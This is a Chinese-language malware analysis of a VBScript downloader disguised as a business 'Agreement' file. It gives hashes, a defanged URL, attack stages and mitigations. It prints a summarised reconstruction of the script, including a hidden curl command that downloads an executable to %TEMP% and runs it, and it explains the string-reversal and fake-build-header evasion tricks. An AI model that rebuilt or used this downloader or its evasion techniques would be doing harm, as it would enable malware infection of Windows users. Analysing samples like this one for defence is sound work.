# [sample] Windows 2026-12 Olympic（CHV-Agent 伪造工程构建头协议诱饵 Agreement.vbs · af6bdd2f）

* **攻击类型**：其他用户行为诱骗 · 商务协议附件伪装、伪造发布注释头与反转字符串拉取执行（Execution / Defense Evasion）
* **活跃时间与地区**：2026-12-02 首次捕获（MalwareBazaar 归档，标签 `Olympic, UKR, vbs`；情报标签含乌克兰语境 `UKR`） · 面向 Windows 桌面终端；具体感染数量与涉案金额未在原档案披露
* **涉事软件与样本**：
  * **诱饵脚本与体积**：原始交付文件名 `Agreement.vbs`（体积 `2,596` 字节 / `99` 行，明文 `Option Explicit` VBScript，文件头魔数 `0x27203d3d`；无数字签名）
  * **归档家族与内部标识**：`Olympic-CHVAgent-VBS`（脚本首部自标 `CHV-Agent / transport shim`，`build tag : 17.4.2114 | channel : rel/prod`；MalwareBazaar 标签：`Olympic, UKR, vbs`；注：原历史索引曾误挂至无关 APT 事件页）
  * **网络与落盘指标（已去活）**：由分段逆序还原的远端地址 `hxxp://raw[.]lofi-stat[.]info/d/sxsn1niz`；本地落地 `%TEMP%\hcs<6位随机数>.exe` 及日志 `%TEMP%\hcs.log`
  * **SHA-256**：`af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0`（本地加密归档 ZIP SHA-256：`afd9e50ff02b1156712adc66017c5c1c8a12c67ff57ac952217278350ec96439`，体积 `1,451` 字节）
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Olympic-CHVAgent-VBS_af6bdd2ffe4b_af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Olympic-CHVAgent-VBS_af6bdd2ffe4b345b.vbs`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：商务协议附件投递与工程构建头伪装

* **行为序列与强迫交互**：
  1. 攻击者将 `2,596` 字节的下载器脚本命名为 `Agreement.vbs` 进行投递，诱使收件人双击启动 `wscript.exe` 执行（样本不含密码输入 UI 或权限确认弹窗）。
  2. 脚本开头伪造规范的工程发布注释头，并穿插 `aCat`、`aSlot`、`aMir` 等填充数组与无害算术循环，使整份脚本低熵可读，规避基于乱码与高熵特征的静态筛选。
* **真实诱骗原话 / 界面文案**：

> **【诱饵文件名与脚本内部伪造构建头（核验自实样第 2–4 行）】**
> * `"Agreement.vbs"`（英语：“协议.vbs”）
> * `' CHV-Agent / transport shim` / `' build tag : 17.4.2114 | channel : rel/prod` / `' note : host helper stays minimal, no policy here`（英语伪造工程元数据：“CHV-Agent / 传输垫片；构建标签：17.4.2114 | 通道：rel/prod；备注：宿主辅助程序保持精简，不含策略”）

#### 阶段 2：字符串反转拼接与 `curl` 静默下载

* **行为序列与强迫交互**：
  1. 脚本利用 `StrReverse` 与 `Chr()` 分别还原命令名称 `curl`、环境变量定界符 `%`、路径分隔符 `\`、引号及分段远端地址 `hxxp://raw[.]lofi-stat[.]info/d/sxsn1niz`。
  2. 随后执行短暂随机休眠（4 轮 `90–299` ms 循环，合计约 `360–1,200` ms），通过 `WScript.Shell` 以隐藏窗口（`0`）同步执行 `cmd /c curl -sS -L -o "%TEMP%\hcs<6位随机数>.exe" ... > "%TEMP%\hcs.log" 2>&1`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：文件非空校验与启动二阶段可执行载荷

* **行为序列与强迫交互**：
  1. 下载完成后，脚本经 `Scripting.FileSystemObject` 检查目标文件存在且体积大于 `0` 字节，随后将工作目录切换至 `%TEMP%` 并通过 `oSh.Run` 启动落盘的 `hcs<随机数>.exe`。
  2. 静态分析边界说明：本单包实样仅包含第一阶段下载器，远端二阶段可执行体未随包归档，后续远控行为依据 MalwareBazaar 情报标注。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **伪造构建头与反转字符串下载框架（提取自本地实样 `af6bdd2f...vbs`，非可执行摘要）**：

```vbscript
' CHV-Agent / transport shim | build tag : 17.4.2114 | channel : rel/prod
' 1. 填充数组与算术循环: aCat / aSlot ("hcs","upd","rly","idx","svc") / aMir ("rel-eu","rel-us",...)
' 2. 逐段 StrReverse 还原目标地址: hxxp://raw[.]lofi-stat[.]info/d/sxsn1niz
' 3. Chr() 还原字符 + WScript.Sleep -> cmd /c curl -sS -L -o "%TEMP%\hcs<6位>.exe" (隐藏执行并记录 hcs.log)
' 4. 非空校验 (GetFile.Size > 0) 后以 CurrentDirectory=%TEMP% 启动执行
```

* **对抗架构与防御缓解**：
  * **架构原理（Execution / Defense Evasion）**：以极简、仿 DevOps 运维脚本外观消除乱码混淆特征，仅对远端地址和 `curl` 关键字采取轻量分段反转与 `Chr()` 拆分，绕过静态特征与熵值模型。
  * **防御缓解措施**：限制终端 `.vbs` 附件执行；对 `wscript.exe` 派生 `cmd.exe` 调用 `curl` 向 `%TEMP%` 下载可执行文件并随即校验大小后直接启动的行为实施拦截。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `Olympic-CHVAgent-VBS_af6bdd2ffe4b345b.vbs` 静态结构核验整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0/](https://bazaar.abuse.ch/sample/af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0/)
  * **完整 SHA-256**：`af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0`（`2,596` 字节；加密归档 ZIP SHA-256：`afd9e50ff02b1156712adc66017c5c1c8a12c67ff57ac952217278350ec96439`，体积 `1,451` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Olympic-CHVAgent-VBS_af6bdd2ffe4b_af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Olympic-CHVAgent-VBS_af6bdd2ffe4b345b.vbs`
